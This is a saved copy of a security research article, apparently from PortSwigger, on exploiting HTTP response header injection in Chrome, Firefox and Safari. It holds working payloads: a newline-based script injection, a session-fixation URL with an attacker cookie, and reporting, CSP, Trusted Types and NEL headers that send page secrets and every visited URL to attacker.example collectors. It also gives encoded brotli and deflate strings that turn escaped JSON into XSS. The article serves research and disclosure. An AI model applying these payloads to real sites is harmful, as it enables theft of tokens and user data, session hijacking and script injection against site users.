---
title: What damage can you do with response header injection?
source: https://portswigger.net/research/response-header-injection
source_host: portswigger.net
clip_date: 2026-12-18T02:47:02+08:00
trace_id: 9df66063-e5c4-4128-925e-588edb701a22
content_hash: 50a40684a5aac65411e2289b227c1ee267d5e7693a6b0d5f08c3785278fbc0f0
status: synced
tags:
  - 漏洞分析
  - 网络工具
series: null
feed_source: PortSwigger Research
ai_summary: 响应头注入并非低危害漏洞：单个注入的响应头即可静默窃取机密、污染缓存、固定会话、植入长达 68 年的客户端日志器，甚至借助压缩绕过转义实现 XSS。
ai_summary_style: key-points
images_status:
  total: 1
  succeeded: 1
  failed_urls: []
notion_page_id: 43975244-d011-81c5-a0da-d35a70a3dcbb
ioc: null
---

> 💡 **AI 总结（key-points）**
>
> 响应头注入并非低危害漏洞：单个注入的响应头即可静默窃取机密、污染缓存、固定会话、植入长达 68 年的客户端日志器，甚至借助压缩绕过转义实现 XSS。
> 
> - **浏览器差异：** Firefox 仅用裸 `\n` 分割头行，因此仅过滤 `\r\n`（CRLF）的防护可被 `%0a` 绕过，从而注入新 Content-Type 与响应体；此绕过仅在 HTTP/1.1 下有效。Firefox 还支持通过 `Link: <data:text/css,...>; rel="StyleSheet"` 注入 CSS。
> - **会话固定：** Safari 的 `Clear-Site-Data: "cookies","storage"` 可先清空站点数据，再配合 `Set-Cookie` 设置攻击者会话；需 HTTPS 且值带引号，可靠做法是用两个响应分别发送清理与置 Cookie。
> - **持久化外泄：** NEL + `Report-To` 头可为源站写入长期策略，`max_age=2147483647`（约 68 年）为 Chrome 接受上限，`success_fraction=1.0` 使每个成功请求都被上报，报告含完整 URL（含查询串）、referer、状态码等。
> - **报告类头滥用：** `CSP report-sample` 泄露内联脚本/事件处理器前 40 字符；Trusted Types 报告模式泄露传入 DOM sink 的运行时数据；`Connection-Allowlist-Report-Only: ();report-to=ep` 上报页面所有连接（含完整文档 URL）。
> - **压缩绕过编码：** 注入 `Content-Encoding: gzip/br/deflate` 可让浏览器先解压再解析；利用 deflate 定长 Huffman 对齐、9 位码位移、copy 指令与 `<img src onerror>`，可在 `htmlspecialchars` 转义下让固定前缀 JSON 解出 `<script>`。Chrome 取最后一个可解析的 Content-Type，故后注入的 `text/html` 生效。

![A syringe injecting a malicious HTTP response header into a browser.](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/924792cc51c65142.png)

**A response header injection is often written off as a low-impact bug. In this post I'll show how a single injected header can silently exfiltrate secrets, poison the browser cache, fix sessions, plant a client-side logger that lasts for decades, and, finally, how I used compression to get XSS through correctly escaped JSON.**

## Introduction

I'm lucky enough to work alongside [Zakhar Fedotkin](https://x.com/zakfedotkin) , [Tom Stacey](https://x.com/t0xodile) and [James Kettle](https://x.com/albinowax) . They're world-class researchers, and spending time with them changes how you look at a bug class. Response header injection is a good example. I don't think it's a common vulnerability, but when you work with those guys you run into it surprisingly often, usually as the first step of something much bigger. If you haven't read Tom's [CRLF-Powered Desync Attacks: Beheading HTTP Streams](https://portswigger.net/research/crlf-powered-desync-attacks) , with [Tobia Righi](https://x.com/m4st3rspl1nt3r) , go and read it now. It takes a CRLF injection and turns it into full desync attacks, including ones launched from the victim's browser.

That paper made me want to answer a narrower question: if all you've got is control over a response header, what can the browser do for you? I went through the Chrome, Firefox and Safari source looking for headers that do interesting things, then tested what I found. Some of these are quick wins, some are a bit mad, and the last two are my favourites.

## Warming up

### Firefox doesn't need the \\r

Browser affected: Firefox

Plenty of header injections get stopped because the application filters `\r\n`. Firefox doesn't need the `\r`. It splits header lines on a bare `\n`, with or without a preceding `\r` ( netwerk/protocol/http/nsHttpTransaction.cpp ). It also ends the headers at an empty line and quietly skips malformed lines instead of failing. So a filter that only looks for CRLF lets this straight through:

`%0aContent-Type:%20text/html%0a%0a<script>alert(document.domain)</script>`

You get a new Content-Type, an empty line, and a body you control. This only works over HTTP/1.1, because HTTP/2 and HTTP/3 reject newlines in header values.

### CSS injection with a Link header

Browser affected:Firefox

Firefox still honours stylesheets supplied through the Link header, and the URL can be a data: URL. That means a header on its own is enough to inject CSS into the page:

`Link: <data:text/css,html:after{content:"PWND!";font-size:400px;color:red;}>; rel="StyleSheet"`

Defacement is the obvious use, but anything you can do with CSS injection is on the table. See the [Frag tool](https://github.com/hackvertor/frag) I created.

### Session fixation with Clear-Site-Data

Browser affected: Safari

Session fixation through Set-Cookie sounds easy, but it often fails in practice. The victim's existing cookie survives if it has a more specific path. A host-only cookie survives when you can only set one with a broader Domain=. A token in localStorage isn't touched at all. Clear-Site-Data solves that, because it wipes the slate first:

https://app.example.com/redirect?next=%0d%0aClear-Site-Data:%20%22cookies%22,%20%22storage%22%0d%0aSet-Cookie:%20session=ATTACKER_PRELOGIN_ID;%20Path=/;%20Secure;%20HttpOnly;%20SameSite=Lax

The victim gets:

`HTTP/1.1 302 Found   Location: /home   Clear-Site-Data: "cookies", "storage"   Set-Cookie: session=ATTACKER_PRELOGIN_ID; Path=/; Secure; HttpOnly; SameSite=Lax`

The victim is logged out and their storage is cleared. When they log back in, one of two things happens:

-   If the app keeps the same session ID across login, my pre-login session is now authenticated as them.
    
-   If it doesn't, they end up working inside my account (login CSRF), and anything they enter is visible to me.
    

Safari only honours Clear-Site-Data over HTTPS, and the values must be quoted ( WebCore/platform/network/HTTPParsers.cpp ). One caveat: the clearing and the cookie storage happen in Safari's network process, so I couldn't confirm from the source whether the Set-Cookie in the same response lands before or after the clear. The reliable version uses two responses: one sends Clear-Site-Data, and a second request (or a sibling subdomain) sets the cookie.

### Turning reflected XSS into stored XSS with No-Vary-Search

Browser affected:Chrome

Chrome's HTTP cache normally keys a response by its exact URL, so /search?q=shoes&ref=a and /search?q=shoes&ref=b are different entries. The No-Vary-Search header tells the cache which query parameters don't matter when matching later requests ( net/http/http_no_vary_search_data.cc ). It's on by default.

Inject No-Vary-Search: params alongside a cache lifetime ( Cache-Control: max-age=... ). That single response is then served from Chrome's disk cache for the same path with any query string, and it survives a browser restart. If the page also has a reflected XSS, the payload comes back every time the victim visits that path. A reflected XSS has become a stored one, without the server ever seeing the request again.

There's a catch: the cache key includes whether the navigation was a cross-site top-level navigation. Planting the entry with a cross-site navigation poisons it for later visits that arrive from other sites, such as links on social media or in email. It doesn't affect typed-in or same-site visits.

## Stealing data with reporting headers

Chrome has quietly become a very capable data-exfiltration engine. A lot of newer headers come with a `report-to` directive, and if you control the headers you control where the reports go. Everything in this section uses:

`Reporting-Endpoints: ep="https://attacker.example/collect"`

### Inline scripts and handlers via CSP report-sample

Browser affected:Chrome, Safari, Firefox

A report-only CSP that blocks all script and asks for samples:

`Content-Security-Policy-Report-Only: script-src 'none' 'report-sample'; report-to ep`

Nothing is actually blocked, but every inline script and event handler generates a report with its first 40 characters. That's often exactly where the secrets are:

`Inline <script> │ var csrfToken="CSRF-INLINE-SECRET-42"; w` `onclick handler │ doSecret('HANDLER-SECRET-77')`

### Runtime DOM data via Trusted Types

Browser affected:Chrome, Firefox, Safari

This one is my favourite of the reporting tricks. Trusted Types in report-only mode reports every string the page's own code passes to a DOM injection sink: the sink name plus the first 40 characters.

`Content-Security-Policy-Report-Only: require-trusted-types-for 'script'; script-src 'report-sample' 'unsafe-inline'; report-to ep` `"sample": "Element innerHTML|<p>Account: victim@example.com, IBAN GB0"` `"sample": "eval|var evalSecret=\"EVAL-SECRET-99\""` `"sample": "Window setTimeout|void \"TIMEOUT-STRING-SECRET\""`

This is data the application renders at runtime from API responses: names, emails, messages, account numbers. It's captured with no XSS at all. Single-page apps that render with innerHTML leak a steady stream of user data.

### Every request the page makes via Connection-Allowlist

Browser affected:Chrome

Connection-Allowlist is a new header that restricts which origins a page can connect to. An empty allowlist blocks everything, and the report-only version blocks nothing but reports everything:

`Connection-Allowlist-Report-Only: ();report-to=ep`

Now every connection the page makes is reported: images, scripts, fetches, form posts, WebSockets. Each report includes the full URL of the request and the full URL of the document, query string included:

`{"type":"connection-allowlist",    "url":"https://site.example/page?…full document URL including query...",    "body":{"connection":"https://cross.test:8444/blocked?token=CROSS-ORIGIN-SECRET","disposition":"report"},    "age":106, "user_agent":"..."}`

Because it's report-only, the page keeps working and the victim notices nothing. Reports need HTTPS for both the page and the endpoint. The upload is a cross-origin request with a CORS preflight, and the page's own allowlist doesn't block it.

## A client-side logger that lasts 68 years: NEL

Browser affected:Chrome

The reporting headers above only work while the injected response is loaded. I wanted something that outlives the page. Network Error Logging (NEL) is a response header that tells the browser to report network requests made to the site to an external endpoint, which a companion Report-To header names.

The important bit is that it's persistent. A single response carrying NEL and `Report-To` stores a policy for that origin in the browser. While that policy is in place, the browser POSTs a JSON report to your collector for every matching request to that origin, on any page, without the header ever being present again:

`Report-To: {"group":"collect","max_age":2147483647,"endpoints":[{"url":"https://collector.attacker.example/nel"}]}` `NEL: {"report_to":"collect","max_age":2147483647,"include_subdomains":false,"success_fraction":1.0,"failure_fraction":1.0}`

A few details matter:

-   max_age of 2147483647 is the largest value Chrome accepts (a signed 32-bit int, about 68 years). There's no other cap ( network_error_logging_service.cc, reporting_header_parser.cc ). Report-To's max_age must also be long, otherwise the endpoint group expires before the NEL policy does.
    
-   success_fraction: 1.0 reports every successful request. The default is 0.0, which only reports failures, so this is the line that turns an error logger into a request logger.
    
-   failure_fraction: 1.0 reports every failed request (this is the default).
    
-   include_subdomains only adds DNS-failure reports for subdomains, so it isn't useful here.
    

Each report contains the full request URL including its query string, the referrer, method, status code, server IP, protocol, timing and user agent. Here's what my collector received after one injected response, as the victim kept browsing:

`[     {       "type": "network-error",       "url": "https://victim.site.test:8443/h?tab=billing&reset_token=RST-123456&...",       "body": {"type": "ok", "method": "GET", "status_code": 200, "referrer": "", "sampling_fraction": 1.0, ...}     },     {       "type": "network-error",       "url": "https://victim.site.test:8443/api/v1/me?access_token=eyJhbGciOi.SECRET",       "body": {"type": "ok", "method": "GET", "status_code": 200,                "referrer": "https://victim.site.test:8443/h?tab=billing&reset_token=RST-123456&…", ...}     },     {       "type": "network-error",       "url": "https://victim.site.test:8443/api/v1/orders",       "body": {"type": "http.error", "method": "POST", "status_code": 501, ...}     }`

Reset tokens, access tokens in query strings, and a map of everything the victim does on the site. It also survives browser restarts. No request bodies or cookies are sent, but you rarely need them when the tokens are sitting in the URL.

There are requirements. The response carrying the headers must be HTTPS with no certificate errors, and not received through a proxy. The collector must be HTTPS and answer the CORS preflight. The policy goes away when the site sends its own NEL header or max_age=0, through Clear-Site-Data, or when the user clears browsing data. In practice, it's rare that a website sends NEL headers unless hosted by Cloudflare, so a single response header injection becomes a long-lived client-side logger of the victim's URLs on that origin.

I showed this technique to my team and Tom pointed out that [Johan Carlsson](https://x.com/joaxcar) had already used it to [exploit Gitlab](https://gitlab.com/gitlab-org/gitlab/-/work_items/504707) which is great and shows the techniques in this post are valuable.

## Getting XSS through escaped data with compression

Browser affected: Chrome, Safari and Firefox

All of that is great, but I really wanted XSS. A common situation is that you can inject a header, but the body is correctly escaped. The reflection goes through htmlspecialchars or equivalent, so <, >, ", ' and & are all encoded. What if the browser decoded the body into something else before rendering it?

That's exactly what Content-Encoding does. If you inject Content-Encoding: gzip, Chrome decompresses the body before parsing it. The escaping is applied to the compressed bytes, and a compressed stream doesn't need to contain a single <. Huffman coding turns <script> into a bit pattern, not into the byte 0x3C.

Chrome's decoders are also very forgiving ( net/filter/ ):

-   Gzip never checks the CRC or length in the footer, and ignores everything after the stream ends. So the rest of the server's page after your reflection is just thrown away.
    
-   Brotli ignores trailing data too, and has no magic bytes or checksum.
    
-   Deflate first tries the zlib format, and if the header doesn't look like zlib it falls back to raw deflate.
    
-   Gzip and deflate both accept a stream that's cut off, as long as what's there decodes cleanly.
    
-   An unknown encoding anywhere in the list switches decoding off entirely, which is handy to know when you're debugging.
    

### Reflection at the start of the body: brotli

The simple case is when your input is the first thing in the body. I wrote a small brotli encoder in Python that searches the format's free choices until no forbidden byte appears in the stream. These are the window size, the Huffman code shapes, the distance parameters and a few others. For <script>alert(1)</script> it finds a 43-byte stream on the second attempt:

`%13%18%00p%04%14U%F4%7B%E5k%D0O%E4%FA%83A%C7%80%1D%85%CB%A8%2A%B0_%BE%BF%F7%EF%E3%F3%FE%EF%9A%1E~%BE%BF%F7%EF%E3%03`

No `<`, `>`, `"`, `'` or `&` anywhere. Inject Content-Encoding: br, reflect that through the escaping, and Chrome decodes it back into <script>alert(1)</script>. The alert fires, and the server's trailing HTML is ignored.

Two limitations:

-   The stream must start the body. A leading < is fatal to brotli: the first byte decodes as a metadata block with a reserved bit set.
    
-   PHP's htmlspecialchars replaces invalid UTF-8. Since PHP 8.1 it uses ENT_SUBSTITUTE, so bytes above 0x7F come out as U+FFFD and the stream is destroyed.
    

That means the brotli version needs an escaping function that leaves high bytes alone. Which brings me to the epic one.

### Escaped JSON with a fixed prefix: deflate

Here's a much more realistic target:

`<?php   header("Content-Encoding: deflate");   ?>   {"data":"<?=htmlspecialchars($_GET['x'])?>"}`

The reflection is correctly escaped, the response is JSON, and the input isn't at the start of the body. I didn't think this was possible at first, but it is.

Step one is realising the server's prefix is part of the compressed stream. {" isn't a zlib header, so Chrome falls back to raw deflate and decodes the server's own bytes as compressed data. The first byte, {, happens to start a final, fixed-Huffman deflate block. The rest of {"data":" decodes as a few junk bytes and stops partway through an unfinished copy instruction. If I supply the remaining bits, my input continues the server's deflate stream.

Step two is the constraint. Every byte I send must survive htmlspecialchars: anything from 0x00 to 0x7F except the five escaped characters. Control characters pass through untouched, which turns out to matter a lot. In fixed Huffman coding, every ASCII character is exactly 8 bits. The nasty consequence is that in a run of consecutive characters, bit 7 of every output byte comes from the same bit of every code in the run. For the output byte to be ASCII, that bit must be 0 in all of them. alert can only be written at one bit alignment, and at that alignment ( and digits are impossible. Any attribute name containing an r can never be followed by =, which rules out both onerror= and src=.

Step three is varying the payload until it fits the compression. There are a few ways to break a run and shift the alignment:

-   \>Bytes above 0x9F are 9-bit codes, so each one shifts the alignment by a bit. They're harmless in free text, as junk attribute names inside a tag ( <img ¥ src …> ), and inside JavaScript comments.
    
-   Non-ASCII JavaScript whitespace. The page is served as UTF-8, and JavaScript treats U+00A0 and U+2028 as whitespace. Each one is two or three 9-bit codes, so you can shift the alignment between JavaScript tokens, even inside an unquoted event handler.
    
-   Template literal line continuations. A backslash followed by U+2028 inside a template literal is removed from the string, so alert\`\\<U+2028>1\` still alerts 1.
    
-   Copy instructions. deflate can copy earlier output. I first write a "dictionary" of useful chunks into harmless free text, things like onerror, r=x and lert. Then I copy them into the payload exactly where literals can't go.
    
-   <img src onerror>. An empty src attribute fires the error event, so I don't need src=x at all.
    

I wrote a search that explores all of those choices exhaustively, tracking the bit alignment as it goes. It learns the page's prefix by reflecting a marker, completes the server's unfinished copy instruction, and then verifies the whole body exactly the way Chrome decodes it. For the page above, it produced this 90-byte value for x:

`L-Xp%60A~%5EI~zzNj~%5EjQQ~QJjIbfNq~%5EN~bJqrQfAIbNjQI~Aj%5ER~JeqYzfnzqQ2P%1EH%23d%11r6%40%05%0A%40%15%0AP%23m%13A%06h%18j%2A%2CX%60%07`

htmlspecialchars leaves it completely unchanged. Chrome decodes the response into some junk, the dictionary, and then `<img src onerror=alert(1) ...>`, and the alert fires. The server's closing "} decodes harmlessly, and because the stream never formally ends, Chrome never gets to the checksum. Escaped JSON, served as text/html by default, turned into XSS by a single header.

It's not universal, and the details matter in a slightly ridiculous way. The pretty-printed version of the same page, with `{` followed by a newline, isn't exploitable: the newline decodes as end-of-block and Chrome reads the checksum out of the server's own text. `{"data": "` with a single space after the colon isn't exploitable either, because the prefix ends in a copy that always points too far back. Plenty of real formats do work though, for example `{"data":"`, `{"q":"?`, `["`, `callback({"q":"` and `Result:`.

If a response already has a Content-Type, a single injected header line is usually enough to change it in Chrome. Chrome doesn't keep the first Content-Type header. It joins every one into a single comma-separated string and uses the last value it can parse, so a Content-Type: text/html injected after the server's own wins outright. If your line lands before the server's, inject Content-Type: text/html;x=" instead. Chrome's splitter respects quotes, and its MIME parser accepts a quote that's never closed, so the server's later application/json is swallowed into a parameter value and the type stays text/html. And if the page is already HTML but correctly escaped, inject the same type with a charset such as ISO-2022-JP. The charset carries over to the server's matching value and can be used to break the escaping.

I've created a [repo with all the tools](https://github.com/hackvertor/response-header-injection) I used to create this attack and the [final PoC](https://portswigger-labs.net/response-header-injection-shdjeuri1/?x=L-Xp%60A~%5EI~zzNj~%5EjQQ~QJjIbfNq~%5EN~bJqrQfAIbNjQI~Aj%5ER~JeqYzfnzqQ2P%1EH%23d%11r6%40%05%0A%40%15%0AP%23m%13A%06h%18j%2A%2CX%60%07) is on PortSwigger labs.

## Wrapping up

Response header injection might not be the most common bug you'll find, but when you do find one, it's worth a lot more than an open redirect or a bit of cache weirdness. A single header can:

-   Quietly exfiltrate inline secrets and runtime DOM data
    
-   Report every request a page makes
    
-   Turn a reflected XSS into a stored one
    
-   Set up session fixation
    
-   Plant a request logger that lasts about 68 years
    
-   And, with a little help from compression, get XSS past HTML encoding
    

So next time someone tells you a header injection is low impact, ask them whether they've tried compressing it.

[Back to all articles](https://portswigger.net/research/articles)
